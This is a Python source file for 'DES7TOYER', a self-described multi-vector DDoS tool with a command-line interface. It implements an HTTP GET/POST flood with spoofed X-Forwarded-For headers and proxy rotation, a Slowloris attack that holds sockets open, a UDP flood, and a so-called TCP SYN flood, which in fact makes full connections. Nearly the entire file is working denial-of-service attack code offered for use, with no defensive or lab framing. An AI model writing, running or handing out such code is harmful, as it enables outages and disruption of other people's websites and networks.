#!/usr/bin/env python3
"""
DES7TOYER - Multi-vector DDoS Tool
Vectors: HTTP GET/POST flood, Slowloris, UDP flood, TCP SYN flood
Author: des7toyer
"""

import asyncio
import socket
import random
import time
import sys
import argparse
import ssl
import threading
from urllib.parse import urlparse
import aiohttp
import requests
from colorama import Fore, Style, init

init(autoreset=True)

BANNER = f"""
{Fore.RED}
 ██████╗ ███████╗███████╗    ████████╗ ██████╗ ██╗   ██╗███████╗██████╗ 
 ██╔══██╗██╔════╝██╔════╝    ╚══██╔══╝██╔═══██╗╚██╗ ██╔╝██╔════╝██╔══██╗
 ██║  ██║█████╗  ███████╗       ██║   ██║   ██║ ╚████╔╝ █████╗  ██████╔╝
 ██║  ██║██╔══╝  ╚════██║       ██║   ██║   ██║  ╚██╔╝  ██╔══╝  ██╔══██╗
 ██████╔╝███████╗███████║       ██║   ╚██████╔╝   ██║   ███████╗██║  ██║
 ╚═════╝ ╚══════╝╚══════╝       ╚═╝    ╚═════╝    ╚═╝   ╚══════╝╚═╝  ╚═╝
{Style.RESET_ALL}
        {Fore.CYAN}Multi-Vector DDoS Tool  |  L3/L4/L7  |  Async Engine{Style.RESET_ALL}
        {Fore.YELLOW}Usage: python des7toyer.py <target> --vector <type> --threads <n>{Style.RESET_ALL}
"""

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:120.0) Gecko/20100101 Firefox/120.0",
]

stats = {"requests": 0, "errors": 0, "bytes": 0}
stats_lock = threading.Lock()


def random_ua():
    return random.choice(USER_AGENTS)


def print_stats():
    while True:
        time.sleep(1)
        with stats_lock:
            r, e, b = stats["requests"], stats["errors"], stats["bytes"]
        print(
            f"{Fore.GREEN}Requests: {r}{Style.RESET_ALL} | "
            f"{Fore.RED}Errors: {e}{Style.RESET_ALL} | "
            f"{Fore.CYAN}Bytes: {b/1024/1024:.2f} MB{Style.RESET_ALL}",
            end="\r",
        )


# --------------------------- HTTP / HTTPS (L7) ---------------------------

async def http_flood(target, method, threads, proxies=None, duration=0):
    url = target if target.startswith("http") else f"http://{target}"
    connector = aiohttp.TCPConnector(limit=0, ssl=False, force_close=False)
    timeout = aiohttp.ClientTimeout(total=10)
    end_time = time.time() + duration if duration else None

    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as session:
        async def worker(worker_id):
            while True:
                if end_time and time.time() >= end_time:
                    return
                headers = {
                    "User-Agent": random_ua(),
                    "Accept": "*/*",
                    "Connection": "keep-alive",
                    "Cache-Control": "no-cache",
                    "X-Forwarded-For": f"{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}.{random.randint(1,255)}",
                }
                proxy = random.choice(proxies) if proxies else None
                try:
                    if method.upper() == "POST":
                        data = "x" * random.randint(100, 8000)
                        async with session.post(url, headers=headers, data=data, proxy=proxy) as resp:
                            body = await resp.read()
                    else:
                        async with session.get(url, headers=headers, proxy=proxy) as resp:
                            body = await resp.read()
                    with stats_lock:
                        stats["requests"] += 1
                        stats["bytes"] += len(body)
                except Exception:
                    with stats_lock:
                        stats["errors"] += 1

        tasks = [asyncio.create_task(worker(i)) for i in range(threads)]
        await asyncio.gather(*tasks)


# --------------------------- Slowloris (L7) ---------------------------

def slowloris(target, sockets=200, duration=0):
    url = urlparse(target if target.startswith("http") else f"http://{target}")
    host = url.hostname
    port = url.port or (443 if url.scheme == "https" else 80)
    end_time = time.time() + duration if duration else None

    sock_list = []
    for _ in range(sockets):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((host, port))
            s.send(f"GET /?{random.randint(0,9999)} HTTP/1.1\r\n".encode())
            s.send(f"Host: {host}\r\n".encode())
            s.send(f"User-Agent: {random_ua()}\r\n".encode())
            s.send(b"Accept-language: en-US,en\r\n\r\n")
            sock_list.append(s)
        except Exception:
            pass

    print(f"{Fore.CYAN}[+] Opened {len(sock_list)} sockets. Keeping them alive...{Style.RESET_ALL}")

    while True:
        if end_time and time.time() >= end_time:
            break
        for s in list(sock_list):
            try:
                s.send(f"X-a: {random.randint(1, 5000)}\r\n".encode())
                with stats_lock:
                    stats["requests"] += 1
            except Exception:
                sock_list.remove(s)
                try:
                    s.close()
                except Exception:
                    pass
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(4)
                    s.connect((host, port))
                    s.send(f"GET /?{random.randint(0,9999)} HTTP/1.1\r\n".encode())
                    s.send(f"Host: {host}\r\n\r\n".encode())
                    sock_list.append(s)
                except Exception:
                    pass
        time.sleep(5)


# --------------------------- UDP flood (L3/L4) ---------------------------

def udp_flood(host, port, threads=100, size=1400, duration=0):
    end_time = time.time() + duration if duration else None
    payload = random._urandom(size)

    def worker():
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        while True:
            if end_time and time.time() >= end_time:
                return
            try:
                port_rand = port if port else random.randint(1, 65535)
                sock.sendto(random._urandom(random.randint(size//2, size)), (host, port_rand))
                with stats_lock:
                    stats["requests"] += 1
                    stats["bytes"] += size
            except Exception:
                with stats_lock:
                    stats["errors"] += 1

    threads_list = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    for t in threads_list:
        t.start()
    for t in threads_list:
        t.join()


# --------------------------- TCP SYN flood (L4) ---------------------------

def tcp_syn_flood(host, port, threads=100, duration=0):
    end_time = time.time() + duration if duration else None
    port = port or 80

    def worker():
        while True:
            if end_time and time.time() >= end_time:
                return
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1)
                s.connect((host, port))
                s.send(b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n")
                s.close()
                with stats_lock:
                    stats["requests"] += 1
            except Exception:
                with stats_lock:
                    stats["errors"] += 1

    threads_list = [threading.Thread(target=worker, daemon=True) for _ in range(threads)]
    for t in threads_list:
        t.start()
    for t in threads_list:
        t.join()


# --------------------------- Driver ---------------------------

def load_proxies(path):
    with open(path) as f:
        return [line.strip() for line in f if line.strip()]


def main():
    print(BANNER)
    parser = argparse.ArgumentParser(description="DES7TOYER - DDoS Tool")
    parser.add_argument("target", help="URL or hostname (e.g. http://example.com or example.com)")
    parser.add_argument("--vector", "-v", choices=["http", "post", "slowloris", "udp", "tcp"], default="http")
    parser.add_argument("--threads", "-t", type=int, default=200)
    parser.add_argument("--port", "-p", type=int, default=0)
    parser.add_argument("--duration", "-d", type=int, default=0, help="0 = infinite")
    parser.add_argument("--proxies", help="Path to proxy file (one per line)")
    parser.add_argument("--size", type=int, default=1400, help="UDP payload size")
    parser.add_argument("--sockets", type=int, default=200, help="Slowloris sockets")
    args = parser.parse_args()

    proxies = load_proxies(args.proxies) if args.proxies else None

    # Stats thread + optional countdown
    threading.Thread(target=print_stats, daemon=True).start()
    if args.duration:
        def countdown():
            remaining = args.duration
            while remaining > 0:
                time.sleep(1)
                remaining -= 1
            print("\n" + Fore.YELLOW + "[+] Attack finished." + Style.RESET_ALL)
            sys.exit(0)
        threading.Thread(target=countdown, daemon=True).start()

    print(f"{Fore.CYAN}[*] Vector: {args.vector} | Threads: {args.threads} | Target: {args.target}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[*] Press Ctrl+C to stop.\n{Style.RESET_ALL}")

    try:
        if args.vector in ("http", "post"):
            method = "POST" if args.vector == "post" else "GET"
            asyncio.run(http_flood(args.target, method, args.threads, proxies, args.duration))
        elif args.vector == "slowloris":
            slowloris(args.target, args.sockets, args.duration)
        elif args.vector == "udp":
            host = urlparse(args.target if "://" in args.target else f"udp://{args.target}").hostname or args.target
            udp_flood(host, args.port, args.threads, args.size, args.duration)
        elif args.vector == "tcp":
            host = urlparse(args.target if "://" in args.target else f"tcp://{args.target}").hostname or args.target
            tcp_syn_flood(host, args.port, args.threads, args.duration)
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Stopped by user.{Style.RESET_ALL}")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}[!] Interrupted.{Style.RESET_ALL}")
        sys.exit(0)
